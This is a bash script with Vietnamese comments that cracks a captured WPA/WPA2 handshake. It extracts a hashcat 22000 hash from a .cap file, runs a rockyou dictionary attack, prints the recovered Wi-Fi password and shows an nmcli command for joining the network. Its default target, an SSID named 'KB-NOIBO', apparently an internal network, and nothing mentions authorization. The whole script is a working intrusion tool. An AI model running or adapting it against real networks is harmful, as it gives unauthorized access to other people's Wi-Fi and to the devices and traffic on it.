#!/usr/bin/env bash
# Crack bằng hashcat + rockyou (sau khi đã có .cap handshake)
# Usage: ./crack-rockyou.sh [SSID]
#        ./crack-rockyou.sh captures/c6-814-02.cap
set -euo pipefail

ROOT="$(cd "$(dirname "$0")" && pwd)"
# shellcheck source=lib/target.sh
source "$ROOT/lib/target.sh"

ARG="${1:-KB-NOIBO}"
HC22000=""
CAP=""
BSSID=""

if [[ -f "$ARG" ]]; then
  CAP="$ARG"
  slug=$(basename "$CAP" | sed 's/-[0-9][0-9]\.cap$//')
  HC22000="$ROOT/captures/${slug}.hc22000"
else
  SSID="$ARG"
  target_set_paths "$SSID"
  CAP=$(target_latest_cap)
  HC22000="$ROOT/captures/${CAP_SLUG}.hc22000"
  target_resolve "$SSID" wlan0 2>/dev/null || true
fi

[[ -f "$CAP" ]] || { echo "Không thấy cap: $CAP"; exit 1; }

if ! target_has_handshake "$CAP"; then
  echo "[-] Chưa có handshake trong $CAP"
  exit 1
fi

for cmd in hcxpcapngtool hashcat; do
  command -v "$cmd" >/dev/null || {
    echo "[-] Cài: sudo pacman -S hcxtools hashcat seclists"
    exit 1
  }
done

ROCKYOU=""
for p in \
  /usr/share/dict/rockyou.txt \
  /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt \
  /usr/share/wordlists/rockyou.txt \
  "$ROOT/wordlists/rockyou.txt"; do
  [[ -f "$p" ]] && ROCKYOU="$p" && break
done

[[ -n "$ROCKYOU" ]] || {
  echo "[-] Không thấy rockyou.txt"
  echo ""
  echo "    CachyOS/Arch — cài từ AUR (nhẹ, chỉ rockyou):"
  echo "      yay -S rockyou hcxtools hashcat"
  echo "    Hoặc full SecLists:"
  echo "      yay -S seclists hcxtools hashcat"
  echo ""
  echo "    Tải tay vào project:"
  echo "      curl -L 'https://github.com/brannondorsey/naive-hashcat/raw/master/rockyou.txt' \\"
  echo "        -o $ROOT/wordlists/rockyou.txt"
  exit 1
}

echo "[*] Cap:    $CAP"
echo "[*] Hash:   $HC22000"
echo "[*] Wordlist: $ROCKYOU ($(wc -l < "$ROCKYOU") dòng)"
echo ""

echo "[1/2] hcxpcapngtool ..."
hcxpcapngtool -o "$HC22000" "$CAP" 2>&1 | tail -5

[[ -s "$HC22000" ]] || { echo "[-] Không tạo được hc22000"; exit 1; }

echo ""
echo "[2/2] hashcat -m 22000 (có thể lâu — GPU nhanh hơn CPU) ..."
hashcat -m 22000 "$HC22000" "$ROCKYOU" --quiet 2>/dev/null || hashcat -m 22000 "$HC22000" "$ROCKYOU"

echo ""
echo "=== Kết quả ==="
hashcat -m 22000 "$HC22000" "$ROCKYOU" --show 2>/dev/null || true

if hashcat -m 22000 "$HC22000" "$ROCKYOU" --show 2>/dev/null | grep -q .; then
  SHOW=$(hashcat -m 22000 "$HC22000" "$ROCKYOU" --show | tail -1)
  # format: hash:mac:mac:ESSID:password — pass là field cuối
  PASS=$(echo "$SHOW" | awk -F: '{print $NF}')
  echo "[+] Pass: $PASS"
  [[ -n "${SSID:-}" && -n "${BSSID:-}" ]] && \
    echo "    nmcli dev wifi connect '$SSID' password '$PASS' bssid '$BSSID'"
else
  echo "[-] Rockyou chưa crack được — pass ngoài rockyou hoặc quá custom"
  exit 1
fi
